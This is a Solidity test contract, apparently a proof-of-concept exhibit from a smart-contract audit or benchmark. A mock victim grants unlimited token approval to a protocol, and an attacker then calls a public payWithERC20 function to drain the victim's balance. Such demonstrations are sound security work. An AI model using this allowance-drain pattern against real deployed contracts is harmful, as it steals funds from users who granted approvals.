// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Victim funds wallet and approves the protocol (normal setup)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker drains the victim's approval through the public payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker failed to drain victim");
    }
}
